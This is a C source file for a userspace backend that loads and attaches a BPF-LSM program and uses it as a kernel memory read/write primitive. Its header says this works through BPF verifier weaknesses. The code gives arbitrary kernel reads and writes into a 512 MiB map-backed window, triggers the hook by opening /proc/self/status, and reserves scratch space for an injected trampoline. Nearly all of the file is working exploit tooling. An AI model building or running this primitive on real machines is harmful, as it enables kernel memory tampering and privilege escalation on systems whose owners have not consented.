/* Vulnerability-backed RW source: kernel read/write through a BPF-LSM program.
 *
 * See tools/vuln-rw/winrw.bpf.c for the verifier reasoning. In short:
 *
 *   read  - bpf_probe_read_kernel() takes its source as an unsafe_ptr scalar,
 *           so no range check applies and any kernel address is reachable.
 *           The helper's destination is a fixed 64-byte stack buffer, so the
 *           value comes back one word at a time in the control map.
 *   write - the helper's destination is ARG_PTR_TO_MEM, which rejects every
 *           PTR_TO_BTF_ID base, so the write goes through a map value. The
 *           verifier bounds that offset by min(value_size, MAX_VAR_OFF), and
 *           the map is sized at 512 MiB to saturate the second bound. Writes
 *           outside the resulting window fail with -ERANGE.
 *
 * The scratch region lmmapper needs for its trampoline is taken from inside
 * the window, because the backend - not the kernel - chooses it.
 */
#define _GNU_SOURCE

#include "lmm_rw.h"

#include <errno.h>
#include <stdio.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

/* libbpf's headers are not -Wpedantic clean. */
#if defined(__clang__)
#pragma clang diagnostic push
#pragma clang diagnostic ignored "-Wpedantic"
#pragma clang diagnostic ignored "-Wgnu-redeclared-enum"
#elif defined(__GNUC__)
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wpedantic"
#endif
#include <bpf/bpf.h>
#include <bpf/libbpf.h>
#if defined(__clang__)
#pragma clang diagnostic pop
#elif defined(__GNUC__)
#pragma GCC diagnostic pop
#endif

#ifndef LMM_VULN_OBJECT
#define LMM_VULN_OBJECT "tools/vuln-rw/winrw.bpf.o"
#endif

/* 512 MiB, matching WINMASK in winrw.bpf.c. */
#ifndef LMM_VULN_WINDOW_SIZE
#ifndef LMM_VULN_WINDOW_SIZE
#define LMM_VULN_WINDOW_SIZE 536870912U
#endif
#endif
/* The trampoline needs only a few dozen bytes; give it a page so the PTE
 * juggling in live_bridge.c has somewhere sane to land. */
#define LMM_VULN_SCRATCH_SIZE 4096U
#define LMM_VULN_SCRATCH_OFFSET 4096U
/* bpf_probe_read_kernel()'s destination is a __u8 bytes[64] stack buffer. */
#define LMM_VULN_MAX_TRANSFER 64U

struct vuln_device {
    struct bpf_object *object;
    int ctl_fd;
    int src_fd;
    int trigger_fd;
    struct bpf_link *link;
    uint64_t window_base;
};

struct vuln_ctl {
    uint64_t address;
    uint64_t length;
    uint32_t operation;
    uint32_t pad;
    uint64_t result;
};

enum vuln_operation {
    VULN_GET_BASE = 0,
    VULN_KREAD = 1,
    VULN_WRITE = 2,
};

static int transfer(struct vuln_device *device, const struct vuln_ctl *command,
                    struct vuln_ctl *out)
{
    uint32_t key = 0;

    /* Opening any file runs the attached LSM hook, which is what executes the
     * program. */
    if (device->trigger_fd >= 0) close(device->trigger_fd);
    device->trigger_fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
    if (device->trigger_fd < 0) return -errno;

    /* The map carries the arguments, so it has to be written *before* the
     * file open that runs the hook; reading the result back afterwards picks
     * up what the program stored. */
    if (bpf_map_update_elem(device->ctl_fd, &key, command, BPF_ANY))
        return -errno;
    if (device->trigger_fd >= 0) close(device->trigger_fd);
    device->trigger_fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
    if (device->trigger_fd < 0) return -errno;
    if (bpf_map_lookup_elem(device->ctl_fd, &key, out))
        return -errno;
    return 0;
}

static int read_kernel(void *state, uint64_t address, void *destination, size_t size)
{
    struct vuln_device *device = state;
    struct vuln_ctl command = { .operation = VULN_KREAD };
    struct vuln_ctl answer = {0};
    size_t done = 0;
    int result;

    while (done < size) {
        uint64_t chunk = size - done;
        uint64_t value = 0;

        if (chunk > 8) chunk = 8;
        command.address = address + done;
        command.length = chunk;
        result = transfer(device, &command, &answer);
        if (getenv("LMM_VULN_DEBUG")) fprintf(stderr,"[dbg] read 0x%llx -> %d len=%llu\n",(unsigned long long)command.address,result,(unsigned long long)answer.length);
        if (result) return result;
        if (answer.length) return (int)answer.length;   /* helper errno */
        value = answer.result;
        memcpy((char *)destination + done, &value, chunk);
        done += chunk;
    }
    return 0;
}

static int write_kernel(void *state, uint64_t address, const void *source, size_t size)
{
    struct vuln_device *device = state;
    uint32_t key = 0;
    struct vuln_ctl command = { .operation = VULN_WRITE };
    struct vuln_ctl answer = {0};
    size_t done = 0;
    int result;

    if (address < device->window_base ||
        address >= device->window_base + LMM_VULN_WINDOW_SIZE) {
        if (getenv("LMM_VULN_DEBUG"))
            fprintf(stderr, "[E] out of window 0x%llx, window 0x%llx..0x%llx\n",
                    (unsigned long long)address,
                    (unsigned long long)device->window_base,
                    (unsigned long long)(device->window_base + LMM_VULN_WINDOW_SIZE));
        return -ERANGE;
    }

    while (done < size) {
        uint64_t chunk = size - done;
        uint64_t value = 0;

        if (chunk > 8) chunk = 8;
        memcpy(&value, (const char *)source + done, chunk);
        command.address = address + done;
        command.length = chunk;
        command.result = address + done - device->window_base;
        if (bpf_map_update_elem(device->src_fd, &key, &value, BPF_ANY))
            return -errno;
        result = transfer(device, &command, &answer);
        if (getenv("LMM_VULN_DEBUG")) fprintf(stderr,"[dbg] write 0x%llx off=0x%llx -> %d res=%llu\n",(unsigned long long)command.address,(unsigned long long)command.result,result,(unsigned long long)answer.result);
        if (result) return result;
        if ((int64_t)answer.result < 0) return (int)answer.result;
        done += chunk;
    }
    return 0;
}

static void close_device(void *state)
{
    struct vuln_device *device = state;

    if (!device) return;
    if (device->trigger_fd >= 0) close(device->trigger_fd);
    if (device->object) bpf_object__close(device->object);
    free(device);
}

static const struct lmm_rw_ops vuln_ops = {
    .read = read_kernel,
    .write = write_kernel,
    .close = close_device,
};

int lmm_rw_open_vuln(struct lmm_rw *rw, const char *object_path)
{
    struct vuln_device *device;
    struct bpf_object *object;
    struct bpf_program *program;
    struct bpf_map *window;
    struct vuln_ctl answer = {0};
    const char *path = object_path ? object_path : LMM_VULN_OBJECT;
    int result;

    if (!rw) return -EINVAL;
    *rw = (struct lmm_rw) {0};

    device = calloc(1, sizeof(*device));
    if (!device) return -ENOMEM;
    device->trigger_fd = -1;

    object = bpf_object__open_file(path, NULL);
    if (!object) {
        result = -errno;
        goto fail;
    }
    window = bpf_object__find_map_by_name(object, "wmap");
    if (!window || bpf_map__set_value_size(window, LMM_VULN_WINDOW_SIZE)) {
        result = -EINVAL;
        goto fail;
    }
    result = bpf_object__load(object);
    if (result) {
        result = -errno;
        goto fail;
    }
    program = bpf_object__find_program_by_name(object, "probe");
    if (!program) {
        result = -EINVAL;
        goto fail;
    }
    device->link = bpf_program__attach_lsm(program);
    if (!device->link) {
        result = -EINVAL;
        goto fail;
    }
    device->object = object;
    device->ctl_fd = bpf_object__find_map_fd_by_name(object, "ctlmap");
    device->src_fd = bpf_object__find_map_fd_by_name(object, "srcmap");
    if (device->ctl_fd < 0 || device->src_fd < 0) {
        result = -EINVAL;
        goto fail;
    }

    {
        struct vuln_ctl command = { .operation = VULN_GET_BASE, .result = 0x5a5aULL };

        result = transfer(device, &command, &answer);
        if (result) goto fail;
        device->window_base = answer.result;
    }
    if (!device->window_base) {
        result = -EINVAL;
        goto fail;
    }

    result = lmm_rw_bind(rw, &vuln_ops, device,
                         device->window_base + LMM_VULN_SCRATCH_OFFSET,
                         LMM_VULN_SCRATCH_SIZE, LMM_VULN_MAX_TRANSFER);
    if (result) goto fail;
    return 0;

fail:
    close_device(device);
    return result;
}
